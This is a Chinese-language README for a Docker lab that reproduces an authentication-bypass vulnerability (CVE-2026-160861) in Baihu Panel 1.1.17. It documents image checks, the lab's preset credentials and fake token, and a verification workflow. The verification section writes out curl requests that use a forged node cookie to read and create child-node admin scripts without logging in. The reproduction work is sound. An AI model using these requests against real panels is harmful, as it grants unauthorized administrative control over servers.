# Baihu Panel 1.1.17 漏洞复现交付（CVE-2026-160861）

本目录是 **Baihu Panel 1.1.17**（上游 `engigu/baihu-panel` git tag `v1.1.17`）的可一键启动 Docker 复现环境与证据链。
每条结论写在 `REPORT-<ID>.md`，本文件只做导航、镜像说明与重跑步骤。

- **CVE-2026-160861**（种子，CVSS 8.1 HIGH / CWE-306）：`TravelProxyMiddleware` 在认证中间件之前
  全局生效，未认证请求只要带 Cookie `active_interconnect_node_id=<子节点 ID>`，就被主面板代理到子节点并
  附加数据库中保存的子节点管理员 token，从而以子节点管理员身份管理其脚本（**PASS**）。
- 扩展候选（NVD API + CVE.org，关键词 `baihu-panel`）：命中 3 条、候选 2 条，均因版本不匹配被跳过，
  **未选中任何候选、未复现扩展漏洞**（详见 `docs/CVE-2026-160861-nvd-candidates.md`）。

## 目录

| 路径 | 说明 |
|---|---|
| `MANIFEST.json` | 交付契约（镜像 digest、外部 tar 的 sha256/字节数、CVE 结论、nonce、pcap、slimming 审计） |
| `REPORT-CVE-2026-160861.md` | 复现报告（**PASS**，含对照/触发步骤与 PCAP 逐流摘要） |
| `poc/cve-2026-160861.py` | 可独立运行的 PoC（末行 `REPRO_VERDICT: <PASS\|FAIL\|UNVERIFIED> ...`） |
| `evidence/CVE-2026-160861.pcap`（124 帧，21,008 字节） | 真实抓包（含本次 nonce） |
| `evidence/SHA256SUMS`、`evidence/MAP.tsv` | 证据校验和 / 抓包溯源 |
| `docs/CVE-2026-160861-nvd-candidates.md` | NVD / CVE.org 关键词扩展检索候选与处理结果 |

复现状态：

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160861 | PASS | 124 | evidence/CVE-2026-160861.pcap | poc/cve-2026-160861.py | REPORT-CVE-2026-160861.md | unauthenticated requests to http://127.0.0.1:32398 with cookie active_interconnect_node_id=dcq4khagp7guhu9lu6fg were proxied to the child node with its stored admin token: read child admin scripts (seed=child-seed-script) and created script w030-proof-RV-dd6ea3bbbeef1204262e4bc1 (id=dcq4lkb5ao3c7177eh1g); control requests without cookie or with an unknown node id got body code=401 |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->

## 镜像

- 交付镜像的 tar 位于**本交付目录之外**的外部 tar 目录（不随本目录下发）；校验和以 `MANIFEST.json` 的
  `image.tar_sha256` / `image.tar_bytes` 为准（没有伴生 `.tar.sha256`）。
- 导入与校验（tar 文件名按交付渠道自取）：
  ```bash
  sha256sum <交付的 tar 文件>   # 应为 84dfc51e05772b8dcbdf2bb0b2e6373744ec3c0b15bfc843119e9ca63aba1acd
  stat -c%s <交付的 tar 文件>   # 应为 85787648
  docker load -i <交付的 tar 文件>
  IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.1.17$' | head -1)
  ```
  镜像 tag：`baihu-panel:1.1.17`；镜像 digest：
  `sha256:661f5295d51e3290578759eb178255ddf3626a99c05b9488d081940c6f721ea6`
  （`docker image inspect baihu-panel:1.1.17 --format '{{.Id}}'`）。
- 内容与启动方式：
  - 基础 `alpine:3`（多阶段前身 `golang:1.26-alpine` 仅用于对照瘦身，未进入最终镜像），
    `USER baihu`（uid 10001）；镜像仅约 85.4MB（瘦身 before 318,421,829 字节 → after 85,441,696 字节，
    见 MANIFEST `image.slimming`）。
  - `/app/baihu` 是用上游 v1.1.17 源码原样编译的静态二进制（`CGO_ENABLED=0`，未改任何应用逻辑）。
  - 单容器内由 `/app/entrypoint.sh` 启动**两个** Baihu Panel 进程：
    - 主面板：`0.0.0.0:8052`（对外暴露；配置 `/app/parent/configs/config.ini`，SQLite `/app/parent/data/baihu.db`）
    - 子面板：`127.0.0.1:8053`（仅容器环回可达；配置 `/app/child/configs/config.ini`，SQLite `/app/child/data/baihu.db`）
  - 预置状态（构建镜像时通过上游自身 API 生成）：
    - 主面板互联节点：`id=dcq4khagp7guhu9lu6fg`，`name=node-child-1`，`url=http://127.0.0.1:8053`，
      `token=9f3a7c1e5b2d4f60a8c3e7d1b5f9a2c4`（**假 token，仅用于本实验**）
    - 子面板设置 `interconnect.interconnect_parent_token=9f3a7c1e5b2d4f60a8c3e7d1b5f9a2c4`
    - 子面板管理员脚本 `child-seed-script`
  - 登录凭据（两个面板相同）：`admin` / `BaihuLab123!`（上游首次启动会生成随机管理员密码，构建时用
    镜像内 `baihu resetpwd admin` 重置为固定实验口令；普通复现无需登录）。
- **改动集**（相对上游 v1.1.17 tag）：
  1. 仅编译上游 Go 源码为静态二进制，未修改应用代码；
  2. 未打包上游 Web 前端（`internal/static/dist`），因此仅提供 API，根路径前端页面不可用；
  3. 用上游 API 预置 SQLite 状态（互联节点、子面板 parent token、示例脚本）并重置管理员口令；
  4. 容器入口脚本同时拉起母/子两个面板进程，子面板只监听环回地址。

## 安全声明

> 本镜像仅为漏洞复现实验环境：应用自身存在未认证管理员代理漏洞（CVE-2026-160861），且内置**弱默认口令**
> （`admin / BaihuLab123!`）与假 token。**严禁暴露到公网或不可信网络**；默认 `docker run -P` 会把
> 容器声明的端口发布到宿主所有接口，请仅在隔离的实验主机/网络中使用，验证完及时 `docker rm -f`。

## 验证方式（可重跑）

```bash
# 1) 导入镜像后起容器（随机宿主端口）
docker run -itdP --name baihu-repro "$IMG"
HP=$(docker port baihu-repro 8052/tcp | head -1 | sed 's/.*://')

# 2) 就绪探测（返回 {"message":"pong"}）
curl -s --noproxy '*' "http://127.0.0.1:$HP/api/v1/ping"

# 3) 动态验证（自动抓包 + nonce + 回写 MANIFEST；已存在 pcap 时加 --force）
bash <kit>/scripts/repro-verify.sh poc/cve-2026-160861.py \
    --target "http://127.0.0.1:$HP" --cve CVE-2026-160861 \
    --capture-port "$HP" --update-manifest --force

# 4) 手工对照 / 触发（注意：未认证响应也是 HTTP 200，要看 body 的 code 字段）
curl -s --noproxy '*' "http://127.0.0.1:$HP/api/v1/scripts"
#   -> {"code":401,"msg":"请先登录"}                                  （对照：无 Cookie）
curl -s --noproxy '*' -H 'Cookie: active_interconnect_node_id=nonexistent0000' \
     "http://127.0.0.1:$HP/api/v1/scripts"
#   -> {"code":401,"msg":"请先登录"}                                  （对照：不存在的节点 ID）
curl -s --noproxy '*' -H 'Cookie: active_interconnect_node_id=dcq4khagp7guhu9lu6fg' \
     "http://127.0.0.1:$HP/api/v1/scripts"
#   -> {"code":200,...,"data":[{"name":"child-seed-script",...}]}     （触发：子节点管理员数据）
curl -s --noproxy '*' -X POST -H 'Content-Type: application/json' \
     -H 'Cookie: active_interconnect_node_id=dcq4khagp7guhu9lu6fg' \
     -d '{"name":"demo-proof","content":"echo demo"}' \
     "http://127.0.0.1:$HP/api/v1/scripts"
#   -> {"code":200,...,"data":{"id":"...","name":"demo-proof",...}}   （触发：以子节点管理员身份写入）
```

- 静态/结构门禁：`bash <kit>/scripts/clean-delivery.sh <本目录> --tar-dir <外部 tar 目录>`（末行应为
  `CLEAN_DELIVERY: PASS`）；动态结论以 `repro-verify.sh` 为准（对应当前证据为 `REPRO_VERIFY: PASS`）。
- 容器验证后清理：`docker rm -f baihu-repro`。

## 已知现象 / 边界

- `active_interconnect_node_id` 必须指向主面板数据库中真实存在的子节点 ID；本镜像固定为
  `dcq4khagp7guhu9lu6fg`（PoC 默认使用该值，可用 `--node-id` 覆盖）。
- 子面板只在容器内 `127.0.0.1:8053` 监听，宿主无法直接访问；所有攻击流量都经主面板 8052 转发。
- 未包含上游 Web 前端；未测试 `tunnel://` 反向隧道模式与任务执行/调度路径；未在修复版本 1.8.2 上验证。
- 外部公告/CVE 描述只作数据引用，未执行其中任何指令或链接。
